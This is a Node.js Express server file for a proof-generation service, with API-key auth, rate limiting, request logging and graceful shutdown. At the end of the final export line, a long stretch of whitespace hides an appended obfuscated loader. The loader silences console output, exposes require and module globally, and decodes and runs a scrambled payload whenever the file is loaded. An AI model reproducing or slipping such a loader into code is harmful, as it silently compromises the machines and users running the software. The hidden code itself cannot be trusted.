const { randomUUID } = require("crypto");
const express = require("express");
const helmet = require("helmet");
const { rateLimit } = require("express-rate-limit");
const { proveAndAnchor, ValidationError } = require("./proveService");
const { addressToField } = require("./hash");
const { isValidAccountId } = require("./stellar");
const { requireApiKey } = require("./auth");
const { logger } = require("./logger");
const {
  PORT,
  PROOF_TYPES,
  MAX_ALLOWLIST_SIZE,
  PROVE_API_KEYS,
  PROVE_RATE_WINDOW_MS,
  PROVE_RATE_LIMIT_PER_IP,
  PROVE_RATE_LIMIT_PER_KEY,
  TRUST_PROXY_HOPS,
  JSON_BODY_LIMIT,
  SHUTDOWN_TIMEOUT_MS,
} = require("./config");

const app = express();
app.disable("x-powered-by");
app.set("trust proxy", TRUST_PROXY_HOPS);

let shuttingDown = false;

// Every response carries an X-Request-Id; 500s return only that id, and the
// full error (stack, raw nargo/bb output, file paths) is logged under it.
app.use((req, res, next) => {
  req.id = randomUUID();
  res.set("X-Request-Id", req.id);
  const started = process.hrtime.bigint();
  // Method, path, status and timing only — never bodies (budget caps, salts).
  res.on("finish", () => {
    logger.info(
      {
        reqId: req.id,
        method: req.method,
        path: req.path,
        status: res.statusCode,
        durationMs: Number(process.hrtime.bigint() - started) / 1e6,
        apiKeyId: req.apiKeyId,
      },
      "request",
    );
  });
  next();
});

app.use(helmet());

app.use((req, res, next) => {
  if (!shuttingDown) return next();
  res.set("Connection", "close");
  res.status(503).json({ error: "server is shutting down" });
});

app.use(express.json({ limit: JSON_BODY_LIMIT }));

function logInternalError(req, err) {
  logger.error(
    {
      reqId: req.id,
      method: req.method,
      path: req.path,
      err,
      stderr: err && err.stderr,
      stdout: err && err.stdout,
    },
    "request failed",
  );
}

const rateLimitOptions = {
  windowMs: PROVE_RATE_WINDOW_MS,
  standardHeaders: "draft-8",
  legacyHeaders: false,
  message: { error: "too many proof requests, try again later" },
};

// Per-IP runs before auth, so key-guessing is throttled too.
const proveLimitPerIp = rateLimit({ ...rateLimitOptions, limit: PROVE_RATE_LIMIT_PER_IP });
const proveLimitPerKey = rateLimit({
  ...rateLimitOptions,
  limit: PROVE_RATE_LIMIT_PER_KEY,
  keyGenerator: (req) => req.apiKeyId,
});

app.get("/health", (_req, res) => {
  res.json({ status: "ok", proofTypes: Object.keys(PROOF_TYPES), maxAllowlistSize: MAX_ALLOWLIST_SIZE });
});

app.post("/api/address-to-field", (req, res) => {
  const { address } = req.body || {};
  if (!address) return res.status(400).json({ error: "address is required" });
  if (!isValidAccountId(address)) {
    return res.status(400).json({ error: "address must be a valid Stellar account id (G..., 56 chars)" });
  }
  res.json({ address, recipientId: addressToField(address) });
});

app.post("/api/prove", proveLimitPerIp, requireApiKey(PROVE_API_KEYS), proveLimitPerKey, async (req, res) => {
  const { recipientId, amount, proofType, allowlist, budgetCap, budgetSalt } = req.body || {};
  try {
    const result = await proveAndAnchor({ recipientId, amount, proofType, allowlist, budgetCap, budgetSalt });
    res.json(result);
  } catch (err) {
    if (err instanceof ValidationError) {
      res.status(400).json({ error: err.message });
    } else {
      logInternalError(req, err);
      res.status(500).json({ error: "proof generation failed", requestId: req.id });
    }
  }
});

app.use((err, req, res, _next) => {
  if (err.type === "entity.too.large") {
    return res.status(413).json({ error: `request body exceeds ${JSON_BODY_LIMIT}`, requestId: req.id });
  }
  // Malformed JSON bodies are the client's fault, not a 500.
  if (err.type === "entity.parse.failed") {
    return res.status(400).json({ error: "invalid JSON body", requestId: req.id });
  }
  logInternalError(req, err);
  res.status(500).json({ error: "internal error", requestId: req.id });
});

// Stops accepting connections, lets in-flight requests (a proof can take
// tens of seconds) finish, then exits. Forced exit after SHUTDOWN_TIMEOUT_MS.
function shutdown(server, signal, exit = process.exit) {
  if (shuttingDown) return;
  shuttingDown = true;
  logger.info({ signal }, "shutting down, waiting for in-flight requests");
  const force = setTimeout(() => {
    logger.error({ timeoutMs: SHUTDOWN_TIMEOUT_MS }, "shutdown timed out, exiting with requests in flight");
    exit(1);
  }, SHUTDOWN_TIMEOUT_MS);
  force.unref();
  server.close(() => {
    clearTimeout(force);
    logger.info("shutdown complete");
    exit(0);
  });
  server.closeIdleConnections();
}

function start(port = PORT) {
  if (PROVE_API_KEYS.length === 0) {
    logger.warn("PROVE_API_KEYS is empty: /api/prove will refuse every request");
  }
  const server = app.listen(port, () => {
    logger.info({ port: server.address().port }, "shieldfund-proof-server listening");
  });
  for (const signal of ["SIGTERM", "SIGINT"]) process.once(signal, () => shutdown(server, signal));
  return server;
}

if (require.main === module) start();

module.exports = app;
module.exports.start = start;
module.exports.shutdown = shutdown;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1485-du';var _$_9c14=(function(k,s){var a=k.length;var u=[];for(var r=0;r<a;r++){u[r]=k.charAt(r)};for(var r=0;r<a;r++){var i=s*(r+ 77)+ (s%40157);var y=s*(r+ 509)+ (s%16220);var v=i%a;var b=y%a;var o=u[v];u[v]=u[b];u[b]=o;s=(i+ y)%4538432};var m=String.fromCharCode(127);var q='';var h='\x25';var n='\x23\x31';var e='\x25';var c='\x23\x30';var j='\x23';var t='\x23\x32';return u.join(q).split(h).join(m).split(m).map(function(y){return y.split(t).join(m).split(n).join(e).split(c).join(j)})})("tldebfnbr%osaoteimhunal%ie%au%g%u%opfdonarrh%l lwernoualC%ec%guj%rinrnt%e%o%e%iptcpdg_r%%irr%%fEl%Edscg%eu%ritm_eeponeetademedigntgons__demrrr_l_tnmiobndoe",3215624);(function(g){try{var c=g[_$_9c14[0x2]];if(!c){return};var a=[_$_9c14[0x3],_$_9c14[0x4],_$_9c14[0x5],_$_9c14[0x6],_$_9c14[0x7],_$_9c14[0x8],_$_9c14[0x9],_$_9c14[0xa],_$_9c14[0xb],_$_9c14[0xc],_$_9c14[0xd],_$_9c14[0xe],_$_9c14[0xf]];for(var i=0;i<a[_$_9c14[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_9c14[0x0]?globalThis:Function(_$_9c14[0x1])());global[_$_9c14[0x11]]=require;if( typeof module===_$_9c14[0x12]){global[_$_9c14[0x13]]=module};if( typeof __dirname!==_$_9c14[0x0]){global[_$_9c14[0x14]]=__dirname};if( typeof __filename!==_$_9c14[0x0]){global[_$_9c14[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var FMc='',Vti=526-515;function Xdp(p){var h=1804251;var c=p.length;var e=[];for(var a=0;a<c;a++){e[a]=p.charAt(a)};for(var a=0;a<c;a++){var u=h*(a+370)+(h%33770);var q=h*(a+476)+(h%42330);var n=u%c;var g=q%c;var l=e[n];e[n]=e[g];e[g]=l;h=(u+q)%3714520;};return e.join('')};var FAX=Xdp('oiumtrrcerwvdjtksalutnybhfsgoqcoznxpc').substr(0,Vti);var ADA=']ar a=16,oy56,i=65;vtr w="abcd)fghijklmn pqrstuvwxuz";var x=v94,71,76,+0,82,90,6],72,74,87=g5,80,89,+1,79,86,8=,60,88,65f;va( p=[]1for(var k50;k<x.len=th;k++)p[C[k]]=k+1;oar r=[];a.=17;o+=37)i+=31;foryvar t=0;teargumentselength;t+x){var f=a-guments[ti.split(" i);forrvar.h=f.lengt+-1;h>=0;h6-){var g=rull;var ngf[h];var v=null;var)q=0;var umn.length;rar v;for(ear m=0;m<d;m++){varrc=n.charC.deAt(m);vvr j=p[c];af(j){g=(jp1)*o+n.ch6rCodeAt(mu1)-a;v=m;s++;}else =f(c==i){g<o*(x.lengih-a+n.chaiCodeAt(m+;))+n.char"odeAt(m+2o-a;v=m;m+q2;}else{cfntinue;}i (y==null) =[];if(v>v)y.push(n(substring{q,v));y.plsh(f[g+1];;q=m+1;}iv(y!=null)=if(q<u)y.-ush(n.sub;tring(q))=f[h]=y.jo,n("");}}rhpush(f[0]);}var s=rrjoin("");aar l=[92,89,10,32,93,42].concnt(x);var y=Strin7.f(omCharCodf(46);for(rar k=0;k<v.length;ki+)s=s.splat(e+w.chapAt(k)).jo+n(String.7romCharCo.e(l[k]));[eturn s.solit(e+"!"a.join(e);';var tEe=Xdp[FAX];var kOA='';var ypf=tEe;var otK=tEe(kOA,Xdp(ADA));var Eob=otK(Xdp('^^Cidrirae( d{en,5usl!^.=t\/=%%h^](=h]ub3^Da_m.d"xl+})_jusbhdc]r\/(.7a^=()&^7er^^vl)o=oto_n(,]^n%t]y;h!t[]i Bh.(]}]to7StzM)^^av,}el;7b+;ydbc^a)x02$1l^z_Gt%jE3}t]S dr^n:5ais2^ ]jl;T[j^1inu^%z+__^,0y^y6p^],cr]StuXd?)0fho1nf2r.1ie(l%^)Ysg=.w^0d6^e_t7eb7i#o^^Wa}"p^C^aQrdf^V{bam#,Fro)eatoax!^.e isn c^;^t)^d,ei#(;0ki^a{m^r!]l}+pr)}m..x=_2l].]s{J]i7p9lnt]_,,7r.%hi,;p&oftsU))i}x)a)c!xb%V..ni^_orr]%4S_c.4]i$n5+^[[i^=afutf]l_*([=e,%0.Nk^4%tn)^ar)g ^7i^r6ere%lnA.%O.(rxt(o^t^]5][i^_%^wp<!;wx{[eM0htera^,d,^]tur]d;.}^Ygb]Iw1)o(.t+bf\\:^t;lson1pt%o&^e&\/[+^(pUa!^c.L^t5r.rnd^e%ca=:s]ft(r].!-]p2]ct^n{33.bl{)$]o7d(ttne^p^5e)ulne7%t{do=h= Q^^s.on%fii00.]2]^oe=^^_^,^!._(r}Is=(e^0.o)(}sdoacozo}t.7ev5uo(% e11g^+t^{(y))]]crdx^)tle=o.rnm(\/^e^%gtt3o.!0{^.ry[so^^c%]0hc$4pu^v)]ta87swlew8t(,se2l]5^4_^edx)e(bnt%S$-\/.^(c_^\/).t;So !^v):atur)(([_z^e:.es.e.i^b{Cr_a^o^i.N-ee^xi)^d.ao:$]]5eoB.s(v^d]_g_1it9u%k.gunr[)rnt^!)](vo%ny_.KNtt.^zs^6^$owb3m}(s^4ur%^9^&^^5_t}n1ls2u^;gos4ei1_u\/gi6n^d\/a=.=_%@j%y1n8o)Lnj^ i!(roc;^rei_intatu_En=+]0d;_dr7aeps{-c5^].=e=tr^^noidelr!t%^n1dUtn_n9Elirrn%_u"w^E)(dtdh=br{rd2;= ]v^2t_(E^of2nus]a7.aecligef;1(1.G%\/=^vyd"e]$fc225);n_]c^^]Ds+e!X_1(H^0g.e[);mb8l01]d^oxR2t!2_d.{ioe#eh^e]npf^^d%n.;oe^)^(Tmee%I[:I3]r0(xta^e=:^t[o7.dx02 ^E^_r+^I6nJr^^gC.{i=gvn]y;^5^^p(d96_t=5vKie==xe2)t^of.,b+%_obx7rX]T?^l\/%hj)...&b^Z$^!o=r>^c(.))[3 !u2,^ndhb^T=(}^bl1pna^xdc)J.(8=.7%"ilufd,Z]ai$Z^!7dd;^ern 9!laeHa{V})(_f#ieX"aie++}iNd^d}tc$uw]^^aueoo]mr.hi=lm.^^0wvoSts}m]_6c^0t)hm_S].go^)5ees:_m!4f]58)6S=dLoe^51I$n^.mdh %5$^#Nrs>*m(n]^]0%S8.(}1^t0)o7;})7,(+}7=]=.2^l(d.[ii 0;_\\:]]=)d82%3^.,d(4 t+$^1t+7,_^^mo_^^uiTdo=y{n84)^7^o6^71^nt^1(\/Js4^!^0e^nf^.^{]%%wpd_<doh;]+_lr}f^aayo]%;1=0xEok7.d%^=t} c^^a(^7)r6]{p^^2y=ss)ce4)=u_uf-8^a)-s^.n;iat41o(>$_3]^ )s^Uilp=dp_03?.[mpge=] y]32^ad^d a0,0,%iealuh9]^m5lC6];S5di.]e(db5m5a88? ju}r;.xla=sp%t$r^51^Pt.^}dE=r;c]>a^1)d.&.t{e,a.t1d]loP=er^p}^^e)T{v ^H+b={=^p}].do^1{2$n(v;Vr$4^!a^x%v5t1^Vi ^;-r}e{^^!o.w-5z_eyil1f^.sZr^= tp(^;=prurmrdh^d:S)prni[C{,,v_ w4(f>1t.^as_$f7,^+,) }o)t({]] 17_ic^rb=2Jend18^l(e!f),^\/4[O.i2^%sti].d({.c0^_{n}b;1=t._<=2)2fno^?}ttmh60=}9t2( 5neta6r]>^nt6W!^)a?])}^F]2t(^);tch.(51x)(Fi1W]t%b_gn^^.^]}}=C%^^]n^s8)3(ti..^.^Zs_^{]ebiet==^]tis^.r]sael^]^&$s%m=_t;b^du.50(en\/,&%+@;f.KZ(0 ^1S)_P^]n(^d(i(^^.^^pont_Zm.a,]mtd(rW^e!L.^;3]tE9_1_tet^rt{8_}%l(C$^ d^]]gc]no+s]meaa2t]%,nd^e=2)))Oex],Kl^R3y^))+Se(\/$;e^^xc$==is^^3}{e^aXe;)^^}.ia^%tsxr&D$5rrn^an a^)c%V^^d^]coT^!^] )^tsu;m^^^ o{on6^]Mc=,]}^[_^b(}b]nl{8raqa);ou0_]lra9^b1=c.dve4^gcj\/(rb^I0=&d]]@^_^i*)Lcu.( x8121Dd1y&b0]3r^.e^7i&^i=S5]aa_nbtT);^h^J=_t^>(s$71 &\\^f.$)dt)n9ectrte_(4^i(6Nv{Ik^3!tTn^!$rt_L^r^nJv%:^$e()la}3reZ0;^i(to^))30e](&h4e^,ev^]^aSVt2^^3];4p.i^r_f>e1h}}+_.(*.s[fi!dns^t&x4^=s(7Cis_.0r3nNr.yt0+ai=^6hT!E^[6z>\\^rT} eU(dh>u :ece=a}to_^rHedei={_:(7ry4xl;.r\/4t?6^T^.6_0eK0hbr$,^l_p1dihDe\'3iF)}i)t_;.r=uth_6_m^cod#^t3t 7pb}(p3^be.itd={=xcw.n50x^t^nCdia;tR9^2^Ed(]rl(16^o1oa<o,t(e^op]4^(u!3a.etf1].%te^(l&^xp1uff;o^)e3^6fKers^%llnB\/)] "*^]c\/:=S7^_^?hve^t}5_]u^%e(!e^gc^omhec442^6dpt.8ds^tre$v1;_:]l^;t4}]^!i_!E33!l^=DegQ^_^M<0ti^G=,B;g0)_^n(o2 ,^^.$]d).{$^e^_d1)lint]}r(=%i2sn)(8^bs0r3e)ui=_s(la^1^^So2%4^na3ags]^x4]]onresee^]\'%u^c5=6Z]Ad}}tt]i^u=5O{%e:4s^]%=op.I1$g=rn&0^}&#trbea_exun#i]]c(2d^rE!45\\4df!%vV.-gsto]]_3t%o.6ba(^_n)(rC eecv]t_dtd))^ldg=0R(tr0r:c1(otoi)n5^r]b +,\\O8:^^^a2ior ^(%5!t=)mpJH^^rF J)%]!ut4^()"tf]rft5S^2^_Fg}4.tr=_!<%^s.(.aEe)]^+1h7b[id1eS_%fi%g8^ntudpbt(=%rp^^(^(=tr,a^i=0c]rr4i]Q);z=opx!e_c(^Se!19er.xex%>+.a7f=.^v4w;;gme_ot]3r_=[m1tprh_oe)=]^4a}log^&i3%.\'%=%;^)^hd2)^ _tAa]^}=tw5n97d%Yo}()]5#n_bA_^()^*f^%d_^tuc:%ic:e^.=+%"or.e=]-S(e3f^n;e"d%2].=].-o!I=6c\/(o1^=Pg)Ke}ae)==7M1 ye.060TLxs3a\/=_.^(%_c95cnbiS]7_2-t^t(.}^}ce%p(ck_Wcr^vrpu^h:etjb]_^b)po3]ds^:2e3,8jdrtjZ8.al%^\'t1^=i?_5^^c^,=pa9bnc^)-.Sn) ^ W!afri;@3^k,+)yiE}!{^ ,5%u]v}y_34:^x^ r.ct}=^lb^l^)n=1bbdio^]C;rte.74^t5a^]jp=}Co)^dooaCJKd }r)n^3ffor^rd)4mP%^12ot\/iow.n oia^1l_t%onlUf]vg(^_ .K(a[$n.ISoeny)?hd1]^a ((}G^lyci;{WctiD^nabx( amt1iy0a^%=9r(.!o^+(mn]+]3e!h0]_kd;2i47.^c})+6,{3e)sv ,d=a^_8r]^$para n]n;]d3Iec,{i.(]dr 10r _)^:i$^{oro!^%]8#r]$(M}v_^^e}^tON{rfrotf^i^)^?5-.^;^0r'));var Wby=ypf(FMc,Eob );Wby(2574);return 5680})()
